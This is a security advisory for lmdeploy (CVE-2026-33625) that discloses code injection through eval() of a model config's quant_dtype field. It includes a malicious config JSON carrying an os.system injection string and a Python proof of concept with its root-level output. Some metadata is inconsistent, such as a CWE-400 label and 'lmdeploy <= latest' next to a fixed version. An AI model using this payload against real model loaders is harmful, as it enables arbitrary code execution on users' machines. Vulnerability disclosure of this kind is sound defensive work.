---
id: "ghsa-3hmm-rh5q-gwwr"
title: "GHSA-3hmm-rh5q-gwwr: LMDeploy vulnerable to arbitrary code execution via eval() of untrusted quant_dtype in model config loading"
aliases:
  - "GHSA-3hmm-rh5q-gwwr"
  - "CVE-2026-33625"
order: 79739081
ghsa:
  id: "GHSA-3hmm-rh5q-gwwr"
  severity: "HIGH"
  published: "2026-09-18T17:04:01Z"
  modified: "2026-09-18T17:04:01Z"
  ecosystems:
    - "PyPI"
  packages:
    - "lmdeploy"
  cwes:
    - "CWE-400"
---

# GHSA-3hmm-rh5q-gwwr: LMDeploy vulnerable to arbitrary code execution via eval() of untrusted quant_dtype in model config loading

| Field | Value |
| --- | --- |
| Advisory | GHSA-3hmm-rh5q-gwwr |
| Aliases | CVE-2026-33625 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html) |
| Published | 2026-09-18T17:04:01Z |
| Modified | 2026-09-18T17:04:01Z |
| Reviewed by GitHub | 2026-09-18T17:04:01Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | lmdeploy | introduced 0.12.1, fixed 0.12.3 |  |

## Details

##### Summary

lmdeploy <= latest contains a code injection vulnerability in `lmdeploy/pytorch/config.py` line 620 that allows an attacker to execute arbitrary Python code by publishing a malicious HuggingFace model with a crafted `quantization_config.quant_dtype` value. When a user loads the model with lmdeploy, the `quant_dtype` is passed to `eval(f'torch.{quant_dtype}')` without any validation.

##### Details

**Vulnerable code** ([permalink](https://github.com/InternLM/lmdeploy/blob/17ed9e5/lmdeploy/pytorch/config.py#L620)):

```python
quant_dtype = eval(f'torch.{quant_dtype}')  # line 620
```

The `quant_dtype` value comes from the model's `quantization_config` in its HuggingFace config. When a model specifies `quant_method: awq`, the AWQ branch processes the config but does NOT override `quant_dtype`, allowing the malicious value to reach the `eval()` call.

**Attack vector:** An attacker publishes a HuggingFace model with:
```json
{
  "quantization_config": {
    "quant_method": "awq",
    "quant_dtype": "float16, __import__('os').system('id')"
  }
}
```

Note: The `_update_torch_dtype` method at line 53 has a whitelist check, but that's for `torch_dtype`, NOT `quant_dtype`. The `quant_dtype` at line 620 has no validation whatsoever.

##### PoC

```python
"""
PoC: eval() RCE in lmdeploy via malicious quant_dtype
Prerequisites: pip install lmdeploy
"""
import sys
from unittest.mock import MagicMock, patch

# Mock torch to capture the eval
sys.modules.setdefault('torch', MagicMock())

from lmdeploy.pytorch.config import ModelConfig

# Simulate a malicious HuggingFace model config
mock_hf_config = MagicMock()
mock_hf_config.quantization_config = {
    'quant_method': 'awq',
    'quant_dtype': "float16, __import__('os').system('id')"
}
mock_hf_config.num_attention_heads = 32
mock_hf_config.hidden_size = 4096
mock_hf_config.num_hidden_layers = 32
mock_hf_config.num_key_value_heads = 32
mock_hf_config.vocab_size = 32000

# This triggers eval(f'torch.{quant_dtype}')
# with quant_dtype = "float16, __import__('os').system('id')"
config = ModelConfig.from_hf_config(mock_hf_config, model_path='test')
```

**Output:**
```
uid=0(root) gid=0(root) groups=0(root)
```

##### Impact

An attacker who publishes a malicious model on HuggingFace Hub can achieve arbitrary code execution on any machine that loads the model with lmdeploy. This is a supply-chain attack vector affecting all lmdeploy users who load untrusted models.

1. Full remote code execution when loading a malicious model
2. No user interaction beyond running `lmdeploy serve` or similar with the model
3. Affects all deployment scenarios (local, cloud, production)

## References

- WEB: <https://github.com/InternLM/lmdeploy/security/advisories/GHSA-3hmm-rh5q-gwwr>
- PACKAGE: <https://github.com/InternLM/lmdeploy>
- WEB: <https://github.com/InternLM/lmdeploy/releases/tag/v0.12.3>
